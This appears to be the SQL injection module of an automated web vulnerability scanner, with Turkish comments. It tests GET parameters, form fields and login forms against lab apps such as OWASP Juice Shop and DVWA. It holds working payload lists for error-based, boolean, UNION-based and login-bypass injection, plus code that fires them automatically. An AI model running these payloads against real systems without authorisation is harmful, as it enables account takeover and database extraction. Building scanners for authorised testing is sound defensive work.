"""
core/dispatcher.py
-------------------
Faz 2 - SQLi doğrulama modülü.
Injection targets listesindeki GET query parametrelerine ve
login formlarına SQLi testleri uygular.

v4 NOTU (çok-bağlamlı payload güçlendirmesi + auth-bypass raporlama fix):

  (1) UNION/bağlam tespiti artık TEK bir enjeksiyon bağlamı ('tek tırnak')
      varsaymıyor. Gerçek uygulamalarda enjeksiyon noktası çoğu zaman
      parantez ve/veya farklı tırnak türleriyle sarılıdır. Örn. OWASP
      Juice Shop ürün aramasında sorgu şöyle:
          SELECT * FROM Products
          WHERE ((name LIKE '%<q>%' OR description LIKE '%<q>%')
                 AND deletedAt IS NULL) ORDER BY name
      Buradan çıkmak için '%<q>%' string'ini kapatıp AÇIK KALAN İKİ
      parantezi de kapatmak gerekir: ...  ')) UNION SELECT ...-- -
      Eski kod sadece "' UNION ... " denediği için bu bağlamı asla
      bulamıyordu. Artık birden çok (prefix, comment) kombinasyonu
      (tek/çift tırnak + 0..3 kapanış parantezi + -- -/#/-- yorum)
      sistematik olarak denenip hangisinin sorguyu yeniden geçerli
      kıldığı (ve marker enjekte edebildiği) bulunuyor. Bu, hiçbir
      uygulamaya özel değil — standart bir SQLi "context discovery"
      yaklaşımı.

  (2) Error-based tespit artık sadece HTTP 500'e bakmıyor; cevap
      GÖVDESİNDE bilinen SQL hata imzaları (sqlite, sequelize, "SQL
      syntax", "unterminated" vb.) varsa da zafiyet sayıyor. Birçok
      uygulama SQL hatasını 200/400 ile gövdede sızdırır.

  (3) AUTH-BYPASS RAPORLAMA BUG'I DÜZELTİLDİ: Eski _is_login_success
      yalnızca JSON'ın KÖKÜNDEKİ "token"/"success" alanlarına bakıyordu.
      OWASP Juice Shop giriş başarısında token'ı İÇ İÇE döndürür:
          {"authentication": {"token": "...", "umail": "..."}}
      Bu yüzden bypass gerçekten çalışsa bile "başarılı" sayılmıyor,
      dolayısıyla zafiyet raporlanmıyordu. Artık token benzeri alanlar
      (token/jwt/authentication/sessionId...) cevabın HER derinliğinde
      recursive aranıyor; ayrıca "yanlış bilgiyle baseline 4xx iken
      payload ile 2xx" geçişi de başarı sinyali sayılıyor.

  (4) scanner.py tarayıcı akışında HTTP capture-replay ile bypass'ı
      ZATEN kanıtladıysa (injection_target üstünde
      _confirmed_auth_bypass_payload işaretli), ve dispatcher'ın kendi
      httpx testi herhangi bir nedenle (rate-limit, farklı cevap) bunu
      doğrulayamadıysa, tarayıcı kanıtına dayanarak yine de onaylı bir
      bulgu üretilir (çift raporlama yapılmadan).

BİLİNEN SINIRLAR:
  - UNION marker'ı metin olarak enjekte edilir; hedef tabloda yalnızca
    sayısal sütunlar olan katı-tipli bir DB (ör. bazı PostgreSQL
    senaryoları) tip hatası verebilir. SQLite (hem denek uygulama hem
    Juice Shop) gevşek tiplidir, sorun olmaz.
  - Bağlam taraması en fazla SQLI_UNION_MAX_COLUMNS sütun ve sınırlı
    sayıda (prefix, comment) kombinasyonu dener.
  - Bu ortamın localhost'unuza erişimi yok; entegrasyondan sonra hem
    denek uygulamanıza hem Juice Shop'a karşı çalıştırıp logu kontrol
    edin.

NOT (canlı terminal): test fonksiyonları async generator'dır; her payload
denemesinde log mesajı yield eder, en sonda {"__result__": result} yield
eder. run_sqli_tests de async generator'dır: en sonda
{"type": "sqli_results_internal", "data": [...]} yield eder. Doğrulanan her
bulgu, hedefin testi biter bitmez ayrıca {"type": "finding", ...} olarak gider.
"""

import json
import random
import string
import httpx

from core.findings import record_result

# ──────────────────────────────────────────────────────────────
# Payload / bağlam sabitleri
# ──────────────────────────────────────────────────────────────

# Error-based: farklı tırnak/parantez bağlamlarını tetiklemek için genişletildi.
SQLI_ERROR_PAYLOADS = ["'", "''", "\\'", "\"", "')", "'))", "`", ");"]

# Cevap gövdesinde bu imzalardan biri varsa (baseline'da yokken) SQL hatası
# sızmış demektir — DB/ORM bağımsız, genel bir set.
SQL_ERROR_SIGNATURES = [
    "sql syntax", "syntax error", "sqlite", "sqlite_error",
    "sequelize", "unterminated", "unclosed quotation",
    "you have an error in your sql", "odbc", "ora-0", "ora-9",
    "postgresql", "psql", "mysql", "mariadb", "native client",
    "sqlstate", "near \"", "no such column", "sqliteexception",
]

SQLI_BOOLEAN_TRUE = "' AND '1'='1"
SQLI_BOOLEAN_FALSE = "' AND '1'='2"

# Login auth-bypass — çeşitli bağlamlar (tek/çift tırnak, parantez, OR/--).
AUTH_BYPASS_PAYLOADS = [
    "' OR '1'='1' -- ",
    "' OR 1=1-- -",
    "' OR '1'='1'-- -",
    "admin' -- ",
    "admin'--",
    "admin' OR '1'='1'-- -",
    "' OR 1=1#",
    "\" OR \"1\"=\"1\"-- -",
    "') OR ('1'='1'-- -",
    "' OR ''='",
]

SQLI_UNION_MAX_COLUMNS = 12

# UNION/bağlam tespitinde denenecek kapanış önekleri (en "kapalı"dan
# en "açık"a doğru; önce parantezli/tırnaklı bağlamlar).
UNION_PREFIXES = ["'))", "')", "'", "\"))", "\")", "\"", "))", ")", ""]
# Yorum sonekleri — SQLite "-- " için sondaki boşluk/karakter şart;
# "-- -" en güvenlisi.
UNION_COMMENTS = ["-- -", "-- ", "#"]


def _log(message: str) -> str:
    return json.dumps({"type": "log", "message": message}, ensure_ascii=False)


def _rand_marker(n=10):
    return "sbxsq" + ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _body_has_sql_signature(text: str) -> bool:
    if not text:
        return False
    low = text.lower()
    return any(sig in low for sig in SQL_ERROR_SIGNATURES)


# ──────────────────────────────────────────────────────────────
# v3: GET/POST istek yardımcısı — tespit mantığı aynı kalsın diye
# tüm istekler buradan geçer. form_field hedefleri için method POST
# olabilir ve kardeş alanlar (base_params) her isteğe eklenir.
# ──────────────────────────────────────────────────────────────

async def _send(client, method, url, param, value, headers, base_params=None):
    params = dict(base_params or {})
    params[param] = value
    if (method or "GET").upper() == "POST":
        return await client.post(url, data=params, headers=headers, timeout=10.0)
    return await client.get(url, params=params, headers=headers, timeout=10.0)


# ──────────────────────────────────────────────────────────────
# UNION-based: bağlam + sütun sayısı + marker enjeksiyonu
# ──────────────────────────────────────────────────────────────

async def _union_probe(client, url, param, baseline_value, baseline_status, headers,
                       method="GET", base_params=None):
    """
    Async generator. İKİ AŞAMALI UNION tespiti (hız + doğruluk için):

      AŞAMA 1 — Bağlam bulma: her (prefix, comment) için enjeksiyonu
        "nötrleyen" (sorguyu yeniden geçerli kılan) bir yük gönderilir
        ({değer}{prefix}{comment}). Yanıtın HTTP durumu baseline'a geri
        dönüyorsa (ör. tek tırnak hata verirken '))  -- - hata vermiyorsa)
        o (prefix, comment) aday bağlamdır. Bu, tüm sütun kombinasyonlarını
        her bağlam için denemekten çok daha hızlıdır.

      AŞAMA 2 — Sütun sayısı + marker: aday bağlam için 1..MAX sütun
        UNION SELECT marker enjekte edilir; marker cevapta aynen görünürse
        bağlam + sütun sayısı doğrulanmış sayılır (veri sızdırma kanıtı).

    En sonda {"__result__": (prefix, comment, ncols, marker, excerpt) | None}.
    """
    for prefix in UNION_PREFIXES:
        for comment in UNION_COMMENTS:
            # AŞAMA 1: nötrleme probu
            neutralize = f"{baseline_value}{prefix}{comment}"
            try:
                nz = await _send(client, method, url, param, neutralize, headers, base_params)
            except Exception:
                continue
            if nz.status_code != baseline_status:
                # Bu bağlam sorguyu geçerli kılmadı (hâlâ hata veya farklı
                # davranış) -> aday değil, sıradaki kombinasyona geç.
                continue

            # AŞAMA 2: aday bağlam için sütun sayısı + marker
            for ncols in range(1, SQLI_UNION_MAX_COLUMNS + 1):
                marker = _rand_marker()
                cols = ",".join([f"'{marker}{i}'" for i in range(ncols)])
                payload = f"{baseline_value}{prefix} UNION SELECT {cols}{comment}"
                try:
                    resp = await _send(client, method, url, param, payload, headers, base_params)
                except Exception:
                    continue
                if resp.status_code < 500 and marker in resp.text:
                    idx = resp.text.find(marker)
                    excerpt = resp.text[max(0, idx - 20): idx + 60]
                    yield _log(
                        f"[SQLi] '{url}' → '{param}' UNION bağlamı bulundu: "
                        f"prefix=\"{prefix}\" comment=\"{comment}\" kolon={ncols}."
                    )
                    yield {"__result__": (prefix, comment, ncols, marker, excerpt)}
                    return
    yield {"__result__": None}


# ──────────────────────────────────────────────────────────────
# GET parametresi SQLi testi
# ──────────────────────────────────────────────────────────────

async def test_sqli_get_target(client: httpx.AsyncClient, target: dict, headers: dict = None):
    """
    Async generator. Log mesajları + en sonda {"__result__": result}.
    Sıra: error-based -> boolean-based -> (enjekte sinyali varsa) UNION.
    UNION doğrulanırsa (veri sızdırma kanıtı) en zengin bulgu olarak öne alınır.
    """
    param = target["param_name"]
    # >>> v3: Hedef bir form_field ise formun gerçek action'ına ve yöntemine
    # (GET/POST) karşı, kardeş alanlar (base_params) eklenerek test edilir.
    # XHR GET-query hedeflerinde davranış eskisiyle aynıdır (method=GET, base_params boş).
    method = (target.get("http_method") or "GET").upper()
    base_params = dict(target.get("sibling_params") or {})
    base_params.pop(param, None)  # enjekte edilen alan base'ten çıkarılır
    url = target.get("action_url") or target["url"]
    baseline_value = (
        target.get("original_value")
        or (target.get("sibling_params") or {}).get(param)
        or "test"
    )

    result = {
        "target": target,
        "vulnerable": False,
        "detection_method": None,
        "evidence": None,
    }

    try:
        yield _log(f"[SQLi] '{url}' → '{param}' parametresi için referans (baseline) istek gönderiliyor ({method})...")
        baseline_resp = await _send(client, method, url, param, baseline_value, headers, base_params)
        baseline_status = baseline_resp.status_code
        baseline_len = len(baseline_resp.text)
        baseline_has_sig = _body_has_sql_signature(baseline_resp.text)

        checks_done = 0  # Cevap alınabilen test sayısı; 0 ise hedef test edilememiştir
        inject_signal = False  # UNION'ı tetiklemeye değer bir enjeksiyon sinyali var mı

        # --- 1. Hata tabanlı ---
        for payload in SQLI_ERROR_PAYLOADS:
            yield _log(f"[SQLi] '{url}' → '{param}' parametresine \"{payload}\" deneniyor (hata tabanlı test)...")
            try:
                err_resp = await _send(client, method, url, param, payload, headers, base_params)
            except Exception:
                continue
            checks_done += 1

            status_jumped_500 = (err_resp.status_code == 500 and baseline_status != 500)
            sig_leaked = (_body_has_sql_signature(err_resp.text) and not baseline_has_sig)
            status_changed = (err_resp.status_code != baseline_status)

            if status_jumped_500 or sig_leaked:
                result["vulnerable"] = True
                result["detection_method"] = "error_based"
                how = "HTTP 500" if status_jumped_500 else "cevap gövdesinde SQL hata imzası"
                result["evidence"] = (
                    f"Payload '{payload}' -> {how} "
                    f"(baseline durum: {baseline_status})."
                )
                inject_signal = True
                yield _log(f"[SQLi] '{url}' → '{param}' parametresinde GÜÇLÜ BELİRTİ bulundu (hata tabanlı).")
                break

            # Zafiyet olarak işaretlemesek de, tek tırnak gibi bir payload
            # durumu değiştiriyorsa bu bir enjeksiyon sinyalidir -> UNION dene.
            if status_changed:
                inject_signal = True

        # --- 2. Boolean tabanlı (error-based bulunmadıysa) ---
        if not result["vulnerable"]:
            yield _log(f"[SQLi] '{url}' → '{param}' parametresine mantıksal (boolean) TRUE/FALSE testi uygulanıyor...")
            try:
                true_resp = await _send(client, method, url, param, baseline_value + SQLI_BOOLEAN_TRUE, headers, base_params)
                false_resp = await _send(client, method, url, param, baseline_value + SQLI_BOOLEAN_FALSE, headers, base_params)
                checks_done += 1
                true_len = len(true_resp.text)
                false_len = len(false_resp.text)
                if true_resp.status_code == 200 and false_resp.status_code == 200:
                    if abs(true_len - baseline_len) < 20 and abs(true_len - false_len) > 20:
                        result["vulnerable"] = True
                        result["detection_method"] = "boolean_based"
                        result["evidence"] = (
                            f"TRUE payload uzunluk={true_len} (baseline={baseline_len}), "
                            f"FALSE payload uzunluk={false_len}."
                        )
                        inject_signal = True
                        yield _log(f"[SQLi] '{url}' → '{param}' parametresinde GÜÇLÜ BELİRTİ bulundu (boolean tabanlı).")
            except Exception:
                pass

        # --- 3. UNION tabanlı (enjeksiyon sinyali varsa; veri sızdırma kanıtı) ---
        # error/boolean zaten doğruladıysa bile UNION'ı deniyoruz: başarılı olursa
        # "veritabanından veri çekilebildi" şeklinde çok daha güçlü bir kanıt sunar.
        if inject_signal or result["vulnerable"]:
            yield _log(f"[SQLi] '{url}' → '{param}' parametresi için UNION-based SQLi (çok-bağlamlı) deneniyor...")
            union_hit = None
            async for item in _union_probe(client, url, param, baseline_value, baseline_status, headers, method=method, base_params=base_params):
                if isinstance(item, dict) and "__result__" in item:
                    union_hit = item["__result__"]
                else:
                    yield item

            if union_hit:
                prefix, comment, ncols, marker, excerpt = union_hit
                result["vulnerable"] = True
                result["detection_method"] = "union_based"
                result["evidence"] = (
                    f"UNION SELECT ile enjekte edilen '{marker}' işaretleyicisi cevap "
                    f"gövdesinde aynen göründü — veritabanından veri çekilebildiği kanıtlandı. "
                    f"Bağlam: prefix=\"{prefix}\", yorum=\"{comment}\", kolon sayısı={ncols}. "
                    f"Gövde örneği: ...{excerpt}..."
                )
                yield _log(f"[SQLi] '{url}' → '{param}' parametresinde ZAFİYET DOĞRULANDI (UNION-based, {ncols} kolon).")
            elif not result["vulnerable"]:
                yield _log(f"[SQLi] '{url}' → '{param}' için UNION bağlamı bulunamadı.")

        if not result["vulnerable"] and checks_done == 0:
            result["error"] = "Test isteklerinin hiçbirine cevap alınamadı"
            yield _log(f"[SQLi] '{url}' → '{param}' parametresi test edilemedi (cevap alınamadı).")
        elif not result["vulnerable"]:
            yield _log(f"[SQLi] '{url}' → '{param}' parametresinde SQLi tespit edilmedi.")

    except Exception as e:
        result["error"] = str(e)

    yield {"__result__": result}


# ──────────────────────────────────────────────────────────────
# Login formu auth-bypass testi
# ──────────────────────────────────────────────────────────────

_TOKEN_KEY_HINTS = ("token", "jwt", "access_token", "accesstoken",
                    "authentication", "sessionid", "session_id", "auth", "bearer")
_SUCCESS_KEY_HINTS = ("success", "authenticated", "loggedin", "logged_in")


def _search_token_like(obj) -> bool:
    """Cevabın herhangi bir derinliğinde token/oturum benzeri (dolu) bir alan var mı."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            kl = str(k).lower()
            if any(h in kl for h in _TOKEN_KEY_HINTS) and v:
                return True
            if any(h in kl for h in _SUCCESS_KEY_HINTS) and v in (True, "true", 1):
                return True
            if _search_token_like(v):
                return True
    elif isinstance(obj, list):
        return any(_search_token_like(x) for x in obj)
    return False


def _is_login_success(resp: httpx.Response, baseline_success: bool = None) -> bool:
    """
    Genel başarı tespiti:
      - 2xx DEĞİLSE başarısız.
      - Cevabın herhangi bir yerinde token/oturum/success benzeri alan varsa başarı.
    (baseline ile karşılaştırma çağıran tarafta yapılıyor.)
    """
    if not (200 <= resp.status_code < 300):
        return False
    try:
        data = resp.json()
        if _search_token_like(data):
            return True
    except Exception:
        # JSON değilse, gövdede token benzeri ipucu ara (ör. "token":"...").
        txt = (resp.text or "").lower()
        if '"token"' in txt or "authentication" in txt or "bearer " in txt:
            return True
    return False


async def test_sqli_login_form(client: httpx.AsyncClient, backend_url: str,
                                username_field: str, password_field: str,
                                confirmed_payload: str = None):
    """
    Async generator. Log mesajları + en sonda {"__result__": result}.
    confirmed_payload: scanner.py tarayıcı akışında zaten doğrulanmış bir
    bypass payload'u varsa, httpx testi başarısız olsa bile tarayıcı
    kanıtına dayanarak bulgu üretilir.
    """
    result = {
        "target": {"url": backend_url, "param_name": username_field, "method": "FORM",
                   "param_source": "login_form"},
        "vulnerable": False,
        "detection_method": None,
        "evidence": None,
    }

    baseline_body = {username_field: "nonexistent_user_xyz", password_field: "wrong_pass_xyz"}
    checks_done = 0  # Cevap alınabilen payload sayısı; 0 ise form test edilememiştir
    try:
        yield _log(f"[SQLi] '{backend_url}' login formu için referans (yanlış bilgiyle) deneme yapılıyor...")
        baseline_status = None
        baseline_success = False
        try:
            baseline_resp = await client.post(backend_url, json=baseline_body, timeout=10.0)
            baseline_status = baseline_resp.status_code
            baseline_success = _is_login_success(baseline_resp)
        except Exception:
            pass

        for payload in AUTH_BYPASS_PAYLOADS:
            yield _log(f"[SQLi] '{backend_url}' login formunda \"{payload}\" ile auth-bypass deneniyor...")
            body = dict(baseline_body)
            body[username_field] = payload
            try:
                resp = await client.post(backend_url, json=body, timeout=10.0)
            except Exception:
                continue
            checks_done += 1

            payload_success = _is_login_success(resp)
            # Başarı: payload ile token/oturum geldi VE baseline'da gelmemişti,
            # YA DA baseline 4xx iken payload 2xx'e döndü (durum iyileşmesi).
            status_improved = (
                baseline_status is not None
                and not (200 <= baseline_status < 300)
                and (200 <= resp.status_code < 300)
            )
            if (payload_success and not baseline_success) or status_improved:
                result["vulnerable"] = True
                result["detection_method"] = "auth_bypass"
                result["evidence"] = (
                    f"'{payload}' kullanıcı adı/e-posta alanına yazıldığında, yanlış şifreyle bile "
                    f"giriş başarılı oldu (baseline durum: {baseline_status}, payload durum: "
                    f"{resp.status_code}). Normalde başarısız olması gerekirdi."
                )
                yield _log(f"[SQLi] '{backend_url}' login formunda AUTH-BYPASS DOĞRULANDI: \"{payload}\"")
                yield {"__result__": result}
                return
    except Exception as e:
        result["error"] = str(e)

    if checks_done == 0 and not confirmed_payload and not result.get("error"):
        result["error"] = "Test isteklerinin hiçbirine cevap alınamadı"

    # httpx testi doğrulayamadı ama tarayıcı akışı (scanner.py) zaten
    # kanıtladıysa, o kanıta dayanarak bulgu üret.
    if not result["vulnerable"] and confirmed_payload:
        result["vulnerable"] = True
        result["detection_method"] = "auth_bypass"
        result["evidence"] = (
            f"Tarama sırasında '{confirmed_payload}' payload'u ile gerçek tarayıcı "
            f"oturumunda (HTTP capture-replay) giriş başarıyla sağlandı; auth-bypass doğrulandı."
        )
        yield _log(f"[SQLi] '{backend_url}' için auth-bypass tarayıcı kanıtıyla DOĞRULANDI: \"{confirmed_payload}\"")

    yield {"__result__": result}


def _group_login_targets(injection_targets: list) -> dict:
    groups = {}
    for t in injection_targets:
        if t.get("param_source") == "login_form" and t.get("backend_url"):
            key = t["backend_url"]
            groups.setdefault(key, []).append(t)
    return groups


def _cookies_from_storage_state(storage_state):
    """
    >>> v3: Playwright storage_state'inden httpx için {name: value} çerez
    sözlüğü çıkar. Çerez-tabanlı oturum kullanan klasik uygulamalarda (ör.
    DVWA: PHPSESSID) form SQLi testlerinin kimlikli sayfalara erişebilmesi
    için gerekli; aksi halde httpx login sayfasına yönlendirilir ve hiçbir
    enjeksiyon test edilemez. Yalnız oturum/istek katmanıdır; tespit mantığı
    (error/boolean/union imzaları) değişmez.
    """
    cookies = {}
    try:
        for c in (storage_state or {}).get("cookies", []):
            name = c.get("name")
            if name:
                cookies[name] = c.get("value", "")
    except Exception:
        pass
    return cookies


async def run_sqli_tests(injection_targets: list, auth_token: str = None, storage_state: dict = None):
    """
    Async generator. GET query hedeflerine, login formlarına VE (v3) keşfedilen
    HTML form alanlarına SQLi testi uygularken log yield eder; en sonda
    {"type": "sqli_results_internal", "data": [...]} yield eder.
    """
    get_targets = [t for t in injection_targets
                   if t.get("method") == "GET" and t.get("param_source") == "query"]

    # >>> v3 (kapsam genişletme): Keşfedilen HTML form parametreleri (form_field)
    # artık SQLi motoruna da besleniyor. Böylece SPA olmayan, klasik GET/POST
    # form tabanlı uygulamaların (ör. DVWA) SQLi'si de bulunabilir. Mevcut XHR
    # GET-query ve login-form yönlendirmesi aynen korunur; tespit mantığı değişmez.
    # Yalnızca gerçek bir HTTP action'ı olan formlar test edilir (React SPA
    # onSubmit sözde-formları action'sız olduğundan dışarıda kalır -> FP riski az).
    # text/search/email/textarea alanları test edilir (password/gizli alanlar hariç).
    form_sqli_targets = [
        t for t in injection_targets
        if t.get("param_source") == "form_field"
        and t.get("action_url")
        and t.get("field_type") in ("text", "search", "email", "textarea")
    ]

    headers = {}
    if auth_token:
        headers["Authorization"] = f"Bearer {auth_token}"

    session_cookies = _cookies_from_storage_state(storage_state)

    results = []
    async with httpx.AsyncClient(follow_redirects=True, cookies=session_cookies) as client:
        for target in get_targets:
            async for item in test_sqli_get_target(client, target, headers=headers):
                if isinstance(item, dict) and "__result__" in item:
                    for msg in record_result(results, item["__result__"], "sqli"):
                        yield msg
                else:
                    yield item

        for target in form_sqli_targets:
            async for item in test_sqli_get_target(client, target, headers=headers):
                if isinstance(item, dict) and "__result__" in item:
                    for msg in record_result(results, item["__result__"], "sqli"):
                        yield msg
                else:
                    yield item

        login_groups = _group_login_targets(injection_targets)
        for backend_url, fields in login_groups.items():
            username_field = next((f["param_name"] for f in fields if f.get("field_type") == "text"), None)
            password_field = next((f["param_name"] for f in fields if f.get("field_type") == "password"), None)
            # scanner'ın tarayıcıda doğruladığı bypass payload'u (varsa).
            confirmed_payload = next(
                (f.get("_confirmed_auth_bypass_payload") for f in fields
                 if f.get("_confirmed_auth_bypass_payload")),
                None
            )
            if username_field and password_field:
                async for item in test_sqli_login_form(
                    client, backend_url, username_field, password_field,
                    confirmed_payload=confirmed_payload
                ):
                    if isinstance(item, dict) and "__result__" in item:
                        for msg in record_result(results, item["__result__"], "sqli"):
                            yield msg
                    else:
                        yield item

    yield json.dumps({"type": "sqli_results_internal", "data": results}, ensure_ascii=False)